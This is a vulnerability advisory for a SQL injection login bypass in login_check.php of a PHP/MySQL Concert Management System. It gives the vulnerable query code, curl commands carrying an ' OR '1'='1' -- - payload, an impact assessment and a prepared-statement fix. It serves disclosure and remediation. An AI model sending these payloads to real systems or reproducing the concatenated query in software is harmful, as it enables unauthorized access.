# CMS-master (code-projects.org) — SQL Injection Authentication Bypass in `login_check.php`

## Summary
`login_check.php` in the **Concert Management System (CMS-master)** PHP/MySQL project
builds its login query by directly concatenating the `id` and `password` POST
parameters into a SQL statement, with no escaping or prepared statements. An
unauthenticated attacker can bypass login entirely using a classic
`' OR '1'='1' -- -` payload and obtain a session for the first user row in the
`users` table (a manager account in the reference deployment).

- **Vulnerability type:** SQL Injection (CWE-89)
- **Affected endpoint:** `POST /CMS-master/login_check.php`
- **Vulnerable parameters:** `id`, `password`
- **Authentication required:** None (pre-auth endpoint)
- **CVSS 3.1:** 9.8 Critical — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

## Affected Product
- **Project:** CMS in PHP, CSS, JavaScript and MySQL ("Concert Management System", folder name `CMS-master`)
- **Vendor / Source:** code-projects.org
- **Version:** 1.0 (archive dated 2020-03-24; SQL dump dated 2013-10-17)
- **Stack:** PHP (tested on 8.2, legacy `mysql_*` calls), MySQL/MariaDB, Apache

## Vulnerable Code
`login_check.php`:
```php
$id   = $_POST['id'];
$pass = $_POST['password'];
$result = mysql_query("SELECT * FROM users where id='$id' and password='$pass'");
$row = mysql_fetch_array($result);
$rowCount = mysql_num_rows($result);
if ($rowCount > 0) {
    // role-based redirect using $row[0] / $row[1] / $row[2]
}
```
No escaping, input validation, or parameterized query is used. The handler
only checks whether the result set is non-empty, then redirects based on the
first row returned.

## Steps to Reproduce

1. **Negative control** — send an invalid credential pair and confirm the app
   rejects it (redirects to `loginattempt.php`):
   ```bash
   curl -sS -D - -o /dev/null -X POST \
     --data-urlencode 'id=cm0000' \
     --data-urlencode 'password=wrongpass' \
     'http://<target>/CMS-master/login_check.php'
   ```

2. **Exploit** — submit the SQLi payload in the `password` field:
   ```bash
   curl -sS -D - -o /dev/null -X POST \
     --data-urlencode 'id=cm0000' \
     --data-urlencode "password=' OR '1'='1' -- -" \
     'http://<target>/CMS-master/login_check.php'
   ```

3. **Observe:** the negative control redirects (`Location:`) to
   `loginattempt.php`, while the payload request redirects to
   `managerhome.php` (or another protected dashboard), confirming an
   authenticated manager session was issued without valid credentials.

A ready-to-run version is in [`poc.sh`](./poc.sh) — just set the `TARGET`
variable to the host under test.

## Impact
An unauthenticated remote attacker can bypass login with a single HTTP
request and obtain a privileged session, gaining access to manager/staff
functionality (event approval, vendor/artist/agent management). Combined
with the application's missing authorization checks on admin pages, this
leads to full application compromise.

## Suggested Fix
Use parameterized queries / prepared statements for all authentication
lookups, hash passwords with `password_hash()` / `password_verify()`, and
call `session_regenerate_id(true)` on successful login:

```php
$stmt = $pdo->prepare('SELECT id, password_hash, role FROM users WHERE id = :id');
$stmt->execute([':id' => $_POST['id']]);
$user = $stmt->fetch();
if ($user && password_verify($_POST['password'], $user['password_hash'])) {
    session_regenerate_id(true);
    $_SESSION['id'] = $user['id'];
    $_SESSION['role'] = (int)$user['role'];
    // redirect based on $user['role']
}
```

## Disclosure
Identified and validated through an authorized security assessment on a
private test deployment. Reported for CVE assignment; no production systems
were accessed.
